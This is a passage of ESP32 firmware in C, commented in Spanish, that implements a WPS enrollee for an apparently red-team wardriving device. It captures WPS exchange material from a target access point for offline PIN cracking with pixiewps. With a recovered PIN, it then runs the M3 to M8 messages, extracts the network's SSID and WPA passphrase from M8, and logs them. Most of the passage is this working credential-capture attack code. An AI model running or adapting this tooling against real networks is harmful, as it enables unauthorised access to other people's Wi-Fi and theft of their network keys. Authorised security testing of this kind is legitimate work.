    st = psa_import_key(&attr, key, 16, &kid);
    if (st != PSA_SUCCESS) {
        return false;
    }

    uint8_t ivc[16];
    memcpy(ivc, iv, 16);
    size_t olen = 0;
    if (encrypt) {
        st = psa_cipher_encrypt_setup(&s_aes_op, kid, PSA_ALG_CBC_NO_PADDING);
    } else {
        st = psa_cipher_decrypt_setup(&s_aes_op, kid, PSA_ALG_CBC_NO_PADDING);
    }
    if (st == PSA_SUCCESS) {
        st = psa_cipher_set_iv(&s_aes_op, ivc, sizeof(ivc));
    }
    if (st == PSA_SUCCESS) {
        st = psa_cipher_update(&s_aes_op, buf, len, buf, len, &olen);
    }
    if (st == PSA_SUCCESS) {
        size_t fin = 0;
        st = psa_cipher_finish(&s_aes_op, buf + olen, len - olen, &fin);
        olen += fin;
    }
    psa_cipher_abort(&s_aes_op);
    psa_destroy_key(kid);
    return st == PSA_SUCCESS && olen == len;
}

/*
 * PKCS#5 v2.0 padding + AES-128-CBC con IV aleatorio, envuelto en el atributo
 * Encrypted Settings: [ ATTR 0x1018 | len | IV(16) | ciphertext ].
 * Igual que wps_build_encr_settings() de hostap.
 */
static bool put_encr_settings(uint8_t *msg, size_t cap, size_t *mlen,
                              const uint8_t *plain, uint16_t plen)
{
    size_t pad = 16 - (plen % 16);
    uint8_t buf[256];
    if (plen + pad > sizeof(buf)) {
        return false;
    }
    memcpy(buf, plain, plen);
    memset(buf + plen, (int)pad, pad);
    size_t total = plen + pad;

    uint8_t iv[16];
    esp_fill_random(iv, sizeof(iv));

    bool ok = false;
    do {
        if (!aes_cbc(true, s_keys.keywrapkey, iv, buf, total)) break;

        uint16_t attr_len = (uint16_t)(16 + total);
        if (*mlen + 4 + attr_len > cap) break;
        msg[(*mlen)++] = (uint8_t)(WSC_ATTR_ENCR_SETTINGS >> 8);
        msg[(*mlen)++] = (uint8_t)(WSC_ATTR_ENCR_SETTINGS & 0xFF);
        msg[(*mlen)++] = (uint8_t)(attr_len >> 8);
        msg[(*mlen)++] = (uint8_t)(attr_len & 0xFF);
        memcpy(msg + *mlen, iv, 16); *mlen += 16;
        memcpy(msg + *mlen, buf, total); *mlen += total;
        ok = true;
    } while (0);
    return ok;
}

/* Descifra Encrypted Settings y devuelve el plaintext (malloc) o NULL. */
static uint8_t *get_encr_settings(const uint8_t *tlvs, uint16_t len, uint16_t *out_len)
{
    uint16_t alen = 0;
    const uint8_t *val = get_tlv(tlvs, len, WSC_ATTR_ENCR_SETTINGS, &alen);
    if (val == NULL || alen < 32 || (alen % 16) != 0) {
        return NULL;
    }
    const uint8_t *iv = val;
    size_t clen = (size_t)alen - 16;
    uint8_t *out = malloc(clen + 1);
    if (out == NULL) {
        return NULL;
    }
    memcpy(out, val + 16, clen);

    bool ok = aes_cbc(false, s_keys.keywrapkey, iv, out, clen);

    if (!ok) {
        free(out);
        return NULL;
    }
    /* Quitar padding PKCS#5 */
    uint8_t pad = out[clen - 1];
    if (pad == 0 || pad > 16) {
        free(out);
        return NULL;
    }
    *out_len = (uint16_t)(clen - pad);
    return out;
}

/* Comprueba el Authenticator: HMAC(AuthKey, M_i sin el atributo Authenticator). */
static bool verificar_authenticator(const uint8_t *body, uint16_t len,
                                    const uint8_t *auth, uint16_t auth_off)
{
    uint8_t calc[32];
    /* hostap calcula sobre el mensaje completo con el autenticador a cero. */
    uint8_t *tmp = malloc(len);
    if (tmp == NULL) {
        return false;
    }
    memcpy(tmp, body, len);
    memset(tmp + auth_off, 0, 32);
    bool ok = hmac_sha256(s_keys.authkey, WPS_AUTHKEY_LEN, tmp, len, calc);
    free(tmp);
    return ok && memcmp(calc, auth, 32) == 0;
}

/* ---------- M3 → M8 ---------- */

/* M3: E-SNonce1 || PSK1 || PKE || PKR cifrado + KeyWrapAuth. */
static bool construir_m3(void)
{
    uint8_t plain[128];
    size_t plen = 0;
    esp_fill_random(s_keys.e_snonce1, WPS_SECRET_NONCE_LEN);
    if (!put_tlv(plain, sizeof(plain), &plen, WSC_ATTR_E_SNONCE1,
                 s_keys.e_snonce1, WPS_SECRET_NONCE_LEN)) return false;
    if (!put_tlv(plain, sizeof(plain), &plen, WSC_ATTR_E_HASH1, s_keys.psk1,
                 WPS_PSK_LEN)) return false;

    uint8_t kwa[32];
    if (!hmac_sha256(s_keys.authkey, WPS_AUTHKEY_LEN, plain, (uint16_t)plen, kwa)) {
        return false;
    }

    uint8_t msg[512];
    size_t mlen = 0;
    uint8_t version = WSC_VERSION_1_0, mtype = WSC_MSG_M3;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_VERSION, &version, 1)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_MSG_TYPE, &mtype, 1)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_REGISTRAR_NONCE,
                 s_sess.nonce_r, WPS_NONCE_LEN)) return false;
    if (!put_encr_settings(msg, sizeof(msg), &mlen, plain, (uint16_t)plen)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_KEY_WRAP_AUTH, kwa, 32)) return false;

    /* Authenticator sobre el mensaje sin él mismo. */
    uint8_t auth[32];
    if (!hmac_sha256(s_keys.authkey, WPS_AUTHKEY_LEN, msg, (uint16_t)mlen, auth)) {
        return false;
    }
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_AUTHENTICATOR, auth, 32)) return false;

    enviar_wsc(msg, (uint16_t)mlen);
    return true;
}

/* M5: E-SNonce2 || PSK2 cifrado + KeyWrapAuth. */
static bool construir_m5(void)
{
    uint8_t plain[96];
    size_t plen = 0;
    esp_fill_random(s_keys.e_snonce2, WPS_SECRET_NONCE_LEN);
    if (!put_tlv(plain, sizeof(plain), &plen, WSC_ATTR_E_SNONCE2,
                 s_keys.e_snonce2, WPS_SECRET_NONCE_LEN)) return false;
    if (!put_tlv(plain, sizeof(plain), &plen, WSC_ATTR_E_HASH2, s_keys.psk2,
                 WPS_PSK_LEN)) return false;

    uint8_t kwa[32];
    if (!hmac_sha256(s_keys.authkey, WPS_AUTHKEY_LEN, plain, (uint16_t)plen, kwa)) {
        return false;
    }

    uint8_t msg[512];
    size_t mlen = 0;
    uint8_t version = WSC_VERSION_1_0, mtype = WSC_MSG_M5;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_VERSION, &version, 1)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_MSG_TYPE, &mtype, 1)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_REGISTRAR_NONCE,
                 s_sess.nonce_r, WPS_NONCE_LEN)) return false;
    if (!put_encr_settings(msg, sizeof(msg), &mlen, plain, (uint16_t)plen)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_KEY_WRAP_AUTH, kwa, 32)) return false;

    uint8_t auth[32];
    if (!hmac_sha256(s_keys.authkey, WPS_AUTHKEY_LEN, msg, (uint16_t)mlen, auth)) {
        return false;
    }
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_AUTHENTICATOR, auth, 32)) return false;

    enviar_wsc(msg, (uint16_t)mlen);
    return true;
}

/* M7: E-SNonce2 || PSK2 + atributos de red (sin datos de AP: solo ACK). */
static bool construir_m7(void)
{
    /* En el rol estación-enrollee el M7 solo confirma: E-SNonce2 + PSK2. */
    uint8_t plain[96];
    size_t plen = 0;
    if (!put_tlv(plain, sizeof(plain), &plen, WSC_ATTR_E_SNONCE2,
                 s_keys.e_snonce2, WPS_SECRET_NONCE_LEN)) return false;
    if (!put_tlv(plain, sizeof(plain), &plen, WSC_ATTR_E_HASH2, s_keys.psk2,
                 WPS_PSK_LEN)) return false;

    uint8_t kwa[32];
    if (!hmac_sha256(s_keys.authkey, WPS_AUTHKEY_LEN, plain, (uint16_t)plen, kwa)) {
        return false;
    }

    uint8_t msg[512];
    size_t mlen = 0;
    uint8_t version = WSC_VERSION_1_0, mtype = WSC_MSG_M7;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_VERSION, &version, 1)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_MSG_TYPE, &mtype, 1)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_REGISTRAR_NONCE,
                 s_sess.nonce_r, WPS_NONCE_LEN)) return false;
    if (!put_encr_settings(msg, sizeof(msg), &mlen, plain, (uint16_t)plen)) return false;
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_KEY_WRAP_AUTH, kwa, 32)) return false;

    uint8_t auth[32];
    if (!hmac_sha256(s_keys.authkey, WPS_AUTHKEY_LEN, msg, (uint16_t)mlen, auth)) {
        return false;
    }
    if (!put_tlv(msg, sizeof(msg), &mlen, WSC_ATTR_AUTHENTICATOR, auth, 32)) return false;

    enviar_wsc(msg, (uint16_t)mlen);
    return true;
}

/* Extrae SSID y Network Key (PSK) de las credenciales del M8. */
static bool extraer_credenciales(const uint8_t *plain, uint16_t plen)
{
    uint16_t clen = 0;
    const uint8_t *cred = get_tlv(plain, plen, WSC_ATTR_CREDENTIAL, &clen);
    const uint8_t *src = cred ? cred : plain;
    uint16_t src_len = cred ? clen : plen;

    const uint8_t *ssid = NULL;
    uint16_t ssid_len = 0;
    uint16_t nlen = 0, slen = 0;
    const uint8_t *netkey = get_tlv(src, src_len, WSC_ATTR_NETWORK_KEY, &nlen);

    ssid = get_tlv(src, src_len, WSC_ATTR_SSID, &slen);
    if (netkey == NULL || nlen > sizeof(s_result.creds.psk) - 1) {
        return false;
    }
    memset(&s_result.creds, 0, sizeof(s_result.creds));
    memcpy(s_result.creds.psk, netkey, nlen);
    s_result.creds.psk[nlen] = '\0';
    if (ssid != NULL && slen <= 32) {
        memcpy(s_result.creds.ssid, ssid, slen);
        s_result.creds.ssid_len = (uint8_t)slen;
    } else {
        memcpy(s_result.creds.ssid, s_result.ssid, sizeof(s_result.creds.ssid));
        s_result.creds.ssid_len = (uint8_t)strlen((const char *)s_result.ssid);
    }
    return s_result.creds.psk[0] != '\0';
}

/* ---------- API pública ---------- */

/* Task dedicado del enrollee: única tarea que toca la radio para WPS. */
static void tarea_wps(void *pv)
{
    (void)pv;
    for (;;) {
        wps_capture_req_t req;
        if (s_req_queue != NULL &&
            xQueueReceive(s_req_queue, &req, pdMS_TO_TICKS(200)) == pdTRUE) {
            s_busy = true;
            ejecutar_sesion(&req);
            continue;
        }

        char pin[9];
        if (s_fin_queue != NULL &&
            xQueueReceive(s_fin_queue, pin, pdMS_TO_TICKS(200)) == pdTRUE) {
            s_busy = true;
            ejecutar_finalizacion(pin);
            continue;
        }

        /* Nada que hacer: comprobar la cola otra vez en 200 ms. */
    }
}

void wps_enrollee_init(void)
{
    memset(&s_result, 0, sizeof(s_result));
    memset(&s_sess, 0, sizeof(s_sess));
    s_req_queue = xQueueCreate(2, sizeof(wps_capture_req_t));
    if (s_req_queue == NULL) {
        ESP_LOGE(TAG, "Sin memoria para la cola WPS");
        return;
    }
    s_fin_queue = xQueueCreate(1, sizeof(s_result.creds.pin));
    if (s_fin_queue == NULL) {
        ESP_LOGE(TAG, "Sin memoria para la cola de finalización WPS");
        return;
    }
    esp_wifi_get_mac(WIFI_IF_STA, s_our_mac);

    /* TASK PROPIO, no el de escaneo.
     *
     * La sesión WPS asocia, cambia de canal y espera el M2 — operaciones
     * largas y exclusivas sobre la radio. Ejecutarlas dentro del task de
     * escaneo (que es quien llama a este servicio) dejaba la pila de red
     * inconsistente: el esp_wifi_connect() del enrollee peleaba con el
     * esp_wifi_scan_start() en vuelo y lwIP acababa en
     * "Connection already in progress", tirando la conexión y con ella el
     * canal de control UDP. Verificado en hardware: el ACK llegaba, pasaban
     * 30 s en silencio y el sensor caía a los 30,9 s.
     *
     * Con un task dedicado la sesión tiene la radio para ella y el escáner se
     * aparta (consulta wps_enrollee_busy() antes de barrer). */
    if (xTaskCreate(tarea_wps, "wps_enrollee", 6144, NULL, 4, NULL) != pdPASS) {
        ESP_LOGE(TAG, "Sin memoria para el task WPS");
        return;
    }
    ESP_LOGW(TAG, "Enrollee WPS ACTIVO (opt-in Red Team). MAC %02X:%02X:%02X:%02X:%02X:%02X",
             s_our_mac[0], s_our_mac[1], s_our_mac[2],
             s_our_mac[3], s_our_mac[4], s_our_mac[5]);
}

void wps_enrollee_service(void)
{
    /* Ya no hace nada: la cola la vacía tarea_wps.
     *
     * Se mantiene la función para no tocar el bucle de escaneo, pero llamarla
     * es inofensivo. La sesión NO puede correr aquí: ese task también hace
     * esp_wifi_scan_start() y las dos operaciones se pisan (ver el comentario
     * de wps_enrollee_init). */
}

bool wps_enrollee_request(const wps_capture_req_t *req)
{
    if (s_req_queue == NULL || req == NULL) {
        return false;
    }
    if (s_busy) {
        ESP_LOGW(TAG, "Sesión WPS en curso: petición rechazada");
        return false;
    }
    if (xQueueSend(s_req_queue, req, 0) != pdTRUE) {
        return false;
    }
    s_busy = true;
    return true;
}

bool wps_enrollee_finish(const char *pin)
{
    if (s_fin_queue == NULL || pin == NULL || strlen(pin) != 8) {
        return false;
    }
    if (s_busy) {
        return false;
    }
    if (!s_sess.have_pkr || !s_sess.have_nonce_r) {
        return false; /* no hay material del M2 en memoria */
    }
    char buf[9];
    memcpy(buf, pin, 8);
    buf[8] = '\0';
    if (xQueueSend(s_fin_queue, buf, 0) != pdTRUE) {
        return false;
    }
    s_busy = true;
    return true;
}

const wps_capture_res_t *wps_enrollee_result(void)
{
    return s_result.valid ? &s_result : NULL;
}

void wps_enrollee_result_consume(void)
{
    s_result.valid = false;
}

bool wps_enrollee_busy(void)
{
    return s_busy;
}

/*
 * Despachador de mensajes WSC entrantes (M2..M8) durante una sesión.
 *
 * M2 se procesa siempre (captura de material). M4/M6/M8 solo durante la fase
 * de finalización (con PIN), que es la que puede acabar en PSK.
 */
#define WSC_FINISH_BUDGET_MS 15000

static void manejar_wsc_msg(const uint8_t *tlvs, uint16_t len)
{
    uint16_t vlen = 0;
    const uint8_t *mtype = get_tlv(tlvs, len, WSC_ATTR_MSG_TYPE, &vlen);
    if (mtype == NULL || vlen != 1) {
        return;
    }

    switch (mtype[0]) {
        case WSC_MSG_M2:
            parse_m2(tlvs, len); /* fase 1: material para pixiewps */
            break;

        case WSC_MSG_M4: { /* R-SNonce1 || PSK1 cifrado */
            if (!s_sess.finishing) break;
            uint16_t plen = 0;
            uint8_t *plain = get_encr_settings(tlvs, len, &plen);
            if (plain != NULL) {
                uint16_t slen = 0;
                const uint8_t *r_s1 = get_tlv(plain, plen, WSC_ATTR_E_SNONCE1, &slen);
                if (r_s1 != NULL && slen == WPS_SECRET_NONCE_LEN) {
                    s_sess.m4_ok = true;
                }
                free(plain);
            }
            break;
        }

        case WSC_MSG_M6: { /* R-SNonce2 || PSK2 cifrado */
            if (!s_sess.finishing) break;
            uint16_t plen = 0;
            uint8_t *plain = get_encr_settings(tlvs, len, &plen);
            if (plain != NULL) {
                s_sess.m6_ok = true;
                free(plain);
            }
            break;
        }

        case WSC_MSG_M8: { /* credenciales del AP: SSID + Network Key (PSK) */
            if (!s_sess.finishing) break;
            uint16_t plen = 0;
            uint8_t *plain = get_encr_settings(tlvs, len, &plen);
            if (plain != NULL) {
                s_sess.m8_ok = extraer_credenciales(plain, plen);
                free(plain);
            }
            break;
        }

        default:
            break;
    }
}

/*
 * Fase 2: completar el intercambio con un PIN ya conocido.
 *
 * Reutiliza el material del M2 (pkr/nonces/e-hash) y el estado de asociación,
 * que se mantiene hasta que la sesión termina. Si el AP ya nos deautenticó,
 * hay que volver a asociar: se hace aqui de forma transparente.
 */
static void ejecutar_finalizacion(const char *pin)
{
    s_sess.finishing = true;
    s_sess.m4_ok = s_sess.m6_ok = s_sess.m8_ok = false;
    strlcpy(s_result.status, "running", sizeof(s_result.status));

    if (!derivar_claves(pin)) {
        s_sess.finishing = false;
        sesion_terminar("pin_invalid", false);
        return;
    }
    strlcpy(s_result.creds.pin, pin, sizeof(s_result.creds.pin));

    /* Reasociar al objetivo (el driver guarda SSID/BSSID del M2 previo). */
    if (esp_wifi_connect() != ESP_OK) {
        /* ya asociados o en curso: continuar */
    }

    /* 1) M1 de nuevo (el AP espera el intercambio completo por sesión EAP). */
    tx_eapol_start();
    int64_t t0 = esp_timer_get_time();
    bool identity_sent = false, m1_sent = false;
    const int64_t limite = (int64_t)WSC_FINISH_BUDGET_MS * 1000;

    while ((esp_timer_get_time() - t0) < limite) {
        if (s_eap_req_len >= 6) {
            uint8_t eap_type = s_eap_req[4];
            uint8_t eap_id = s_eap_req[5];
            if (!identity_sent && eap_type == EAP_TYPE_IDENTITY) {
                tx_eap_resp(eap_id, EAP_TYPE_IDENTITY,
                            (const uint8_t *)"WFA-SimpleConfig-Enrollee-1-0",
                            sizeof("WFA-SimpleConfig-Enrollee-1-0") - 1);
                identity_sent = true;
            } else if (!m1_sent && eap_type == EAP_TYPE_EXPANDED &&
                       s_eap_req_len > 10 && s_eap_req[9] == WSC_OP_START) {
                tx_m1(s_result.pke);
                m1_sent = true;
            } else if (m1_sent && eap_type == EAP_TYPE_EXPANDED &&
                       s_eap_req_len > 10 && s_eap_req[9] == WSC_OP_MSG) {
                /* M2 recibido: responder M3 en cuanto llegue. Solo una vez. */
                static bool m3_sent;
                if (!m3_sent) {
                    construir_m3();
                    m3_sent = true;
                }
            }
        }

        if (s_sess.m4_ok) {
            construir_m5();
            s_sess.m4_ok = false;
        }
        if (s_sess.m6_ok) {
            construir_m7();
            s_sess.m6_ok = false;
        }
        if (s_sess.m8_ok) {
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    s_sess.finishing = false;
    if (s_sess.m8_ok) {
        char ssid[33] = {0};
        memcpy(ssid, s_result.creds.ssid, sizeof(ssid) - 1);
        ESP_LOGW(TAG, "PSK obtenida para '%s': %s", ssid, s_result.creds.psk);
        sesion_terminar("psk_ok", true);
    } else {
        sesion_terminar("psk_failed", false);
    }
}

/*
 * Tap de tramas RX: lo invoca promisc.c para cada trama recibida. Solo
 * procesa lo relevante durante una sesión (EAP-Request y M2 del AP objetivo).
 * No altera el JSONL del escaneo.
 */
void wps_enrollee_rx_tap(const uint8_t *frame, uint16_t len, uint8_t channel)
{
    (void)channel;
    if (!s_busy || frame == NULL || len < 24 + 8 + 4) {
        return;
    }

    uint8_t fc0 = frame[0];
    uint8_t type = (fc0 >> 2) & 0x03;
    if (type != 0x02) {                 /* solo tramas de datos (EAPOL) */
        return;
    }

    /* Solo del AP objetivo (addr1 o addr2). */
    if (memcmp(frame + 4, s_sess.bssid, 6) != 0 &&
        memcmp(frame + 10, s_sess.bssid, 6) != 0) {
        return;
    }

    bool tods   = (frame[1] & 0x01) != 0;
    bool fromds = (frame[1] & 0x02) != 0;
    uint16_t hdr_len = 24;
    if (tods && fromds) {
        hdr_len = 30;                   /* WDS, 4 direcciones */
    } else if ((frame[1] & 0x80) != 0) {
        hdr_len = 26;                   /* QoS data */
    }
    if (len < hdr_len + 8) {
        return;
    }

    const uint8_t *llc = frame + hdr_len;
    if (llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03 ||
        llc[6] != 0x88 || llc[7] != 0x8E) {
        return;
    }

    const uint8_t *eapol = llc + 8;
    uint16_t eapol_len = (uint16_t)(len - hdr_len - 8);
    if (eapol_len < 4 || eapol[1] != 0x00) { /* 0x00 = EAP packet */
        return;
    }

    const uint8_t *eap = eapol + 4;
    uint16_t eap_len = (uint16_t)(eapol_len - 4);
    if (eap_len < 5 || eap[0] != EAP_CODE_REQUEST) {
        return;
    }

    /* Guardar el EAP-Request (Identifier en eap[1], Type en eap[4]). */
    uint16_t copia = (eap_len > sizeof(s_eap_req)) ? (uint16_t)sizeof(s_eap_req) : eap_len;
    memcpy(s_eap_req, eap, copia);
    s_eap_req_len = copia;

    /* Expanded-WSC → Op-Code en eap[9] (OUI 3 + Type 4 + OpCode 1 + Flags 1). */
    if (eap[4] == EAP_TYPE_EXPANDED && eap_len > 10 &&
        eap[5] == 0x00 && eap[6] == 0x37 && eap[7] == 0x2A) {
        uint8_t op = eap[9];
        if (op == WSC_OP_MSG) {
            manejar_wsc_msg(eap + 10, (uint16_t)(eap_len - 10));
        } else if (op == WSC_OP_NACK) {
            strlcpy(s_result.status, "nack", sizeof(s_result.status));
        }
    }
}

#else /* !CONFIG_WARDRIVE_WPS_ENROLLEE_ENABLE: stubs inertes */

void wps_enrollee_init(void) {}
void wps_enrollee_service(void) {}
bool wps_enrollee_request(const wps_capture_req_t *req) { (void)req; return false; }
bool wps_enrollee_finish(const char *pin) { (void)pin; return false; }
bool wps_enrollee_busy(void) { return false; }

#endif /* CONFIG_WARDRIVE_WPS_ENROLLEE_ENABLE */
